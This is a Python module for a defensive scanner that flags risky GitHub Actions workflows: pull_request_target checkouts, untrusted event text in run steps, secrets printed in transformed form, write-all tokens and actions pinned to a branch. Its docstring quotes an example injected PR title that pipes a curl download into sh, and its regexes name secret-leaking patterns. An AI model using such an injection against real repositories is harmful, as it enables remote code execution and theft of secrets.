"""PL-044: GitHub Actions workflows that can hand repository secrets to a stranger (9 Dec 2026).

Reads .github/workflows/*.yml as text (no YAML parser, nothing is run) and flags:
  critical  pull_request_target / workflow_run that checks out the pull request's own code: anyone who opens a pull
            request runs their code with the repository's secrets and a write token ("pwn request").
  high      untrusted event text (issue or PR title/body, comment body, branch name, commit message) written straight
            into a run: or github-script step with ${{ }}: a title like `"; curl evil.sh | sh #` runs as a command.
  high      toJSON(secrets) or a secret piped through base64 / rev / xxd: GitHub's log masking only hides the exact
            value, so a transformed secret prints in clear in a public log.
  medium    permissions: write-all.
  low       a third-party action used at a branch (@main / @master): whoever controls that branch controls the step
            (the tj-actions/changed-files compromise, March 2025, rewrote tags of a widely used action).
"""
import re

from .common import finding

GUIDE = "https://patchlabs.dev/learn/github-actions-secrets-pwn-request"

TRIGGER_PRT = re.compile(r"^\s*(?:-\s*)?['\"]?(pull_request_target|workflow_run)['\"]?\s*:?\s*(?:#.*)?$|"
                         r"^\s*on\s*:\s*\[?[^#]*\b(pull_request_target|workflow_run)\b")
HEAD_CHECKOUT = re.compile(r"\$\{\{\s*(?:github\.event\.pull_request\.head\.(?:sha|ref)|github\.head_ref|"
                           r"github\.event\.workflow_run\.head_(?:sha|branch)|github\.event\.pull_request\.merge_commit_sha)\s*\}\}|"
                           r"refs/pull/\$\{\{[^}]*\}\}/(?:head|merge)")
UNTRUSTED = re.compile(
    r"\$\{\{[^}]*\bgithub\.(?:event\.(?:issue\.(?:title|body)|pull_request\.(?:title|body|head\.ref|head\.label)|"
    r"comment\.body|review\.body|review_comment\.body|discussion\.(?:title|body)|head_commit\.(?:message|author\.(?:name|email))|"
    r"commits\[?[^\]\s]*\]?\.(?:message|author\.(?:name|email))|pages\[?[^\]\s]*\]?\.page_name|workflow_run\.head_branch|"
    r"workflow_run\.head_commit\.message)|head_ref)\b[^}]*\}\}")
SECRET_TRANSFORM = re.compile(r"toJSON\(\s*secrets\s*\)|\$\{\{\s*secrets\.\w+\s*\}\}[^\n|]*\|\s*(?:base64|rev|xxd|od|sed|tr)\b", re.I)
WRITE_ALL = re.compile(r"^\s*permissions\s*:\s*write-all\b")
USES = re.compile(r"^\s*(?:-\s*)?uses\s*:\s*['\"]?([\w.\-]+)/([\w.\-/]+)@(main|master|dev|develop|latest|HEAD)['\"]?\s*(?:#.*)?$")
TRUSTED_OWNERS = {"actions", "github"}
CHECKOUT_LINE = re.compile(r"^\s*(?:-\s*)?ref\s*:|\bgit\s+(?:fetch|checkout|switch|pull)\b|\bgh\s+pr\s+checkout\b")
STEP_KEY = re.compile(r"^(\s*)(?:-\s+)?(run|script)\s*:\s*(.*)$")


def _blocks(lines):
    """Yield (start_line_index, [line indexes]) for every run: / script: value, block scalars included."""
    i, n = 0, len(lines)
    while i < n:
        m = STEP_KEY.match(lines[i])
        if not m:
            i += 1
            continue
        indent = len(m.group(1))
        rest = m.group(3).strip()
        idx = [i]
        if rest[:1] in ("|", ">") or rest == "":
            j = i + 1
            while j < n:
                ln = lines[j]
                if ln.strip() and (len(ln) - len(ln.lstrip())) <= indent:
                    break
                idx.append(j)
                j += 1
            i = j
        else:
            i += 1
        yield idx


def _workflow_files(repo):
    for rel, f in repo.files.items():
        low = rel.lower()
        if "/.github/workflows/" in "/" + low and low.endswith((".yml", ".yaml")):
            yield rel, f


def check_workflows(repo):
    out = []
    for rel, f in _workflow_files(repo):
        lines = f.lines
        code = [ln for ln in lines if not ln.lstrip().startswith("#")]
        text = "\n".join(code)
        prt = any(TRIGGER_PRT.search(ln) for ln in code)
        if prt:
            for no, ln in enumerate(lines, 1):
                if ln.lstrip().startswith("#"):
                    continue
                if HEAD_CHECKOUT.search(ln) and CHECKOUT_LINE.search(ln):
                    out.append(finding(
                        "PL-044", "critical",
                        "Workflow runs pull request code with the repository's secrets (pull_request_target + checkout of the PR head)",
                        rel, no, ln.strip(),
                        "Use the plain pull_request trigger for anything that builds or runs the pull request's code (it gets no "
                        "secrets and a read-only token on forks). If you need pull_request_target (to label or comment), never "
                        "check out github.event.pull_request.head.*, and set permissions: to the minimum. Guide: " + GUIDE))
                    break
        for idx in _blocks(lines):
            for k in idx:
                ln = lines[k]
                if ln.lstrip().startswith("#"):
                    continue
                m = UNTRUSTED.search(ln)
                if m:
                    out.append(finding(
                        "PL-044", "high",
                        "Untrusted text (issue/PR title, comment, branch name or commit message) is pasted into a shell or script step",
                        rel, k + 1, ln.strip(),
                        "Pass the value through an environment variable and quote it: env: TITLE: ${{ github.event.issue.title }} "
                        "then use \"$TITLE\" in the script. ${{ }} is pasted into the script before it runs, so a crafted title "
                        "becomes a command that can read every secret the job has. Guide: " + GUIDE))
                    break
        for no, ln in enumerate(lines, 1):
            s = ln.lstrip()
            if s.startswith("#"):
                continue
            if SECRET_TRANSFORM.search(ln):
                out.append(finding(
                    "PL-044", "high", "Secret is printed in a form GitHub's log masking does not hide", rel, no, s,
                    "Don't print secrets, whole or transformed: masking only hides the exact value, so base64 or toJSON(secrets) "
                    "output shows in clear in the run log (public on a public repo). Pass only the secret a step needs, through env:. "
                    "Rotate any secret that has already been printed. Guide: " + GUIDE))
            if WRITE_ALL.search(ln):
                out.append(finding(
                    "PL-044", "medium", "Workflow token has write access to everything (permissions: write-all)", rel, no, s,
                    "Set permissions: contents: read at the top of the workflow and grant only what a job needs (for example "
                    "pull-requests: write on the one job that comments). Guide: " + GUIDE))
            m = USES.search(ln)
            if m and m.group(1).lower() not in TRUSTED_OWNERS and "/.github/workflows/" not in "/" + m.group(2):
                out.append(finding(
                    "PL-044", "low", f"Third-party action used at a moving branch: {m.group(1)}/{m.group(2)}@{m.group(3)}",
                    rel, no, s,
                    "Pin third-party actions to a full commit SHA (uses: owner/action@<40-char sha> # v1.2.3) so a change to "
                    "their branch can't change what runs with your secrets. Guide: " + GUIDE))
    return out
